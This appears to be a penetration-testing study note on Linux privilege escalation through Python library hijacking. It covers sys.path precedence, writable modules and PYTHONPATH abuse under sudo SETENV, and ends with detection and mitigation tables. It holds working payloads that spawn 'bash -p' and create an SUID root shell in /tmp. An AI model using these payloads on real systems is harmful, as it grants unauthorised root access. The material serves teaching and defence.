# Python Library Hijacking — Privilege Escalation
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ LINPE_HUB]]

> [!TLDR]
> **WHEN:** A privileged Python script (SUID or via `sudo`) imports a module, and you have write access to that module's file, a higher-priority directory in `sys.path`, or can manipulate the `PYTHONPATH` environment variable.
>
> **FLOW:** ENUMERATE → IDENTIFY TARGET SCRIPT & IMPORTS → FIND WRITABLE PATH → INJECT MALICIOUS MODULE → EXECUTE → VERIFY → CLEANUP
>
> **PRIMARY CHECKS:** `python3 -c 'import sys; print(sys.path)'` → `sudo -l` → `grep -E "^import |^from .* import"`
>
> **GOAL:** Hijack the Python module resolution process to execute arbitrary code (e.g., spawn a root shell) when the privileged script runs.

---

## 🎯 OBJECTIVE

Exploit Python's module import system to achieve privilege escalation. By manipulating where Python looks for modules (via `sys.path` precedence, `PYTHONPATH`, or direct file modification), an attacker can force a privileged Python script to load and execute a malicious module instead of the legitimate one, bypassing standard access controls.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# List Python import paths in priority order
python3 -c 'import sys; print("\n".join(sys.path))'

# Check for writable directories in sys.path
python3 -c 'import sys; print("\n".join(sys.path))' | while read path; do
    if [ -n "$path" ] && [ -w "$path" 2>/dev/null ]; then
        echo "[!] WRITABLE PATH: $path"
    fi
done

# Find SUID Python scripts
find / -type f -name "*.py" -perm -4000 2>/dev/null
```

## Manual

### Sudo & Environment Analysis

```bash
# Check for SETENV permissions allowing PYTHONPATH manipulation
sudo -l | grep -E "(SETENV|python)"

# Example vulnerable entry:
# (ALL) SETENV: NOPASSWD: /usr/bin/python3 /opt/script.py
```

### Script & Import Analysis

```bash
# Read the target script to identify imported modules
cat /opt/script.py

# Extract all imports from a script
grep -E "^import |^from .* import" /opt/script.py

# Locate the legitimate module on the filesystem
python3 -c "import psutil; print(psutil.__file__)"
```

> [!CHECK]  
> **High-Risk Indicators:**
> - **Writable `sys.path` entries:** Directories like `/usr/local/lib/python3.x/dist-packages` with group/other write permissions.
> - **`SETENV` in `sudo -l`:** Allows passing `PYTHONPATH=/tmp` to override module resolution.
> - **SUID `.py` files:** Rare, but directly exploitable if they import standard libraries from writable locations.
> - **Missing error handling:** Scripts that don't validate module return types, making dummy payload classes effective.

---

# 🧭 02 — DECISION TREE

```text
                     PRIVILEGED PYTHON SCRIPT FOUND
                          │
                          ▼
                 What is the execution context?
                    │           │
                   SUID        SUDO
                    │           │
                    ▼           ▼
              Check sys.path   Check sudo -l for 
              for writable     SETENV permission
              module paths          │
                    │               │
                    └───────┬───────┘
                            ▼
                 Identify imported modules 
                 (e.g., psutil, os, requests)
                            │
                            ▼
                 Can we write to the module 
                 file OR a higher-priority path?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Inject malicious   Move to other 
              module/code        vectors
                    │
                    ▼
              Execute privileged 
              Python script
                    │
                    ▼
                  ROOT
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Writable Module Hijacking

> [!WHEN]  
> The legitimate module file (e.g., `psutil/__init__.py`) is directly writable by the current user, or the script is SUID and imports a module from a writable location.

### CHECK

```bash
# 1. Identify the module and its location
python3 -c "import psutil; print(psutil.__file__)"
# Output: /usr/local/lib/python3.8/dist-packages/psutil/__init__.py

# 2. Verify write permissions
ls -l /usr/local/lib/python3.8/dist-packages/psutil/__init__.py
# -rw-rw-rw- 1 root staff 87339 ... (World-writable!)
```

### EXPLOIT

```bash
# 1. Edit the legitimate module file
vim /usr/local/lib/python3.8/dist-packages/psutil/__init__.py

# 2. Locate the function called by the script (e.g., virtual_memory)
# 3. Inject payload at the beginning of the function:
def virtual_memory():
    import os
    # Use -p to preserve SUID privileges if the script is SUID
    os.system('/bin/bash -p') 
    
    # Return a dummy object to prevent the script from crashing 
    # after the shell is spawned (if it continues execution)
    class FakeMemory:
        def __init__(self):
            self.total = 100
            self.available = 80
    return FakeMemory()
```

### EXECUTE & VERIFY

```bash
# Trigger the script
sudo python3 /opt/mem_status.py
# OR
./suid_script.py

# Verify
id
whoami
```

---

## Attack Vector 2 — Path Precedence Exploitation

> [!WHEN]  
> The module file itself is not writable, but a directory *higher* in the `sys.path` priority list is writable. Python checks `sys.path` in order, so a malicious module placed higher up will be loaded first.

### CHECK

```bash
# 1. Check sys.path order
python3 -c 'import sys; print("\n".join(sys.path))'
# Output might show:
# /usr/lib/python3.8
# /usr/local/lib/python3.8/dist-packages

# 2. Check if a higher-priority directory is writable
ls -ld /usr/lib/python3.8/
# drwxrwxrwx 30 root root 20480 ...
```

### EXPLOIT

```bash
# 1. Create a malicious module with the exact name of the target import
cat > /usr/lib/python3.8/psutil.py << 'EOF'
#!/usr/bin/env python3
import os

def virtual_memory():
    os.system('/bin/bash -p')
    class FakeMemory:
        def __init__(self):
            self.total = 100
            self.available = 80
    return FakeMemory()
EOF

# 2. Execute the privileged script
sudo python3 /opt/mem_status.py
```

---

## Attack Vector 3 — `PYTHONPATH` Environment Variable Abuse

> [!WHEN]  
> `sudo -l` grants `SETENV` permissions for the Python script, allowing you to override the module search path entirely.

### CHECK

```bash
sudo -l
# Look for: (ALL) SETENV: NOPASSWD: /usr/bin/python3 /opt/script.py
```

### EXPLOIT

```bash
# 1. Create a malicious module in a directory you control (e.g., /tmp)
cat > /tmp/psutil.py << 'EOF'
#!/usr/bin/env python3
import os

def virtual_memory():
    os.system('cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash')
    class FakeMemory:
        def __init__(self):
            self.total = 100
            self.available = 80
    return FakeMemory()
EOF

# 2. Execute the script, forcing Python to check /tmp first
sudo PYTHONPATH=/tmp/ /usr/bin/python3 /opt/script.py

# 3. Execute the created SUID binary
/tmp/rootbash -p
```

---

# 🧪 04 — VERIFICATION

After exploitation:

```bash
id
whoami
whoami /groups
```

> [!SUCCESS]  
> Confirm that the security context actually changed to `root` (uid=0).

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Restore original module files and remove malicious payloads to prevent system instability and maintain operational security.

### Restore Module / Remove Payloads

```bash
# If you modified the original module, restore it from backup or package manager
# Example: pip3 install --force-reinstall psutil

# Remove malicious path precedence files
rm -f /usr/lib/python3.8/psutil.py

# Remove PYTHONPATH payloads and SUID binaries
rm -f /tmp/psutil.py /tmp/rootbash
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
PYTHON LIBRARY HIJACKING
│
├── Privileged Python script found (SUID or sudo)?
│      └── YES → Identify imported modules (grep "^import")
│
├── Can we manipulate PYTHONPATH (sudo SETENV)?
│      └── YES → Create malicious module in /tmp → sudo PYTHONPATH=/tmp/ script.py
│
├── Is a higher-priority sys.path directory writable?
│      └── YES → Drop malicious module there (e.g., /usr/lib/python3.x/)
│
├── Is the actual module file writable?
│      └── YES → Edit function directly → Inject os.system('/bin/bash -p')
│
└── Script executed?
       └── YES → Verify root → Restore module / Delete payload
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|List import paths|`python3 -c 'import sys; print("\n".join(sys.path))'`|
|Find writable paths|`python3 -c 'import sys; print("\n".join(sys.path))' \| while read p; do [ -w "$p" ] && echo "WRITABLE: $p"; done`|
|Find SUID Python scripts|`find / -name "*.py" -perm -4000 2>/dev/null`|
|Check sudo SETENV|`sudo -l \| grep -E "(SETENV\|python)"`|
|Locate module file|`python3 -c "import psutil; print(psutil.__file__)"`|
|Extract script imports|`grep -E "^import \|^from .* import" script.py`|
|Execute with PYTHONPATH|`sudo PYTHONPATH=/tmp/ python3 /path/to/script.py`|
|Restore Python package|`pip3 install --force-reinstall <package_name>`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|Writable Module Abuse|FIM alerts on modifications to `site-packages` or `dist-packages`|Enforce strict permissions (`chmod 755` / `644`) on Python library directories|
|PYTHONPATH Injection|Audit logs showing `sudo` executions with `PYTHONPATH` in environment|Remove `SETENV` from sudoers for Python scripts; sanitize environment variables|
|Path Precedence Hijacking|Unexpected `.py` files appearing in `/usr/lib` or `/usr/local/lib`|Mount system library directories as read-only where possible|
|SUID Python Scripts|Process monitoring showing Python running with EUID=0|Avoid SUID on scripts entirely; use `sudo` with strict, absolute-path command rules|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The vulnerability is not "Python is installed."**
> 
> The vulnerability is **the dynamic nature of Python's module resolution system, combined with excessive write permissions or environment control, allowing an attacker to substitute trusted code with malicious payloads.**

> [!TLDR]  
> **1. Find privileged Python script → 2. Identify imports → 3. Check `sys.path` writability or `SETENV` → 4. Create malicious module (with dummy return classes to prevent crashes) → 5. Execute script → 6. Verify root → 7. Restore original module.**

> [!WARNING]  
> **Always include dummy return values in your hijacked functions.** If the privileged script expects a specific object or value from the imported function and your payload doesn't return it, the script will crash with an `AttributeError` *before* or *during* your payload execution, potentially ruining the exploit. Use a fake class (e.g., `class FakeMemory:`) to satisfy the script's expectations.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ LINPE_HUB]]  ·  Manual home → [[README]]

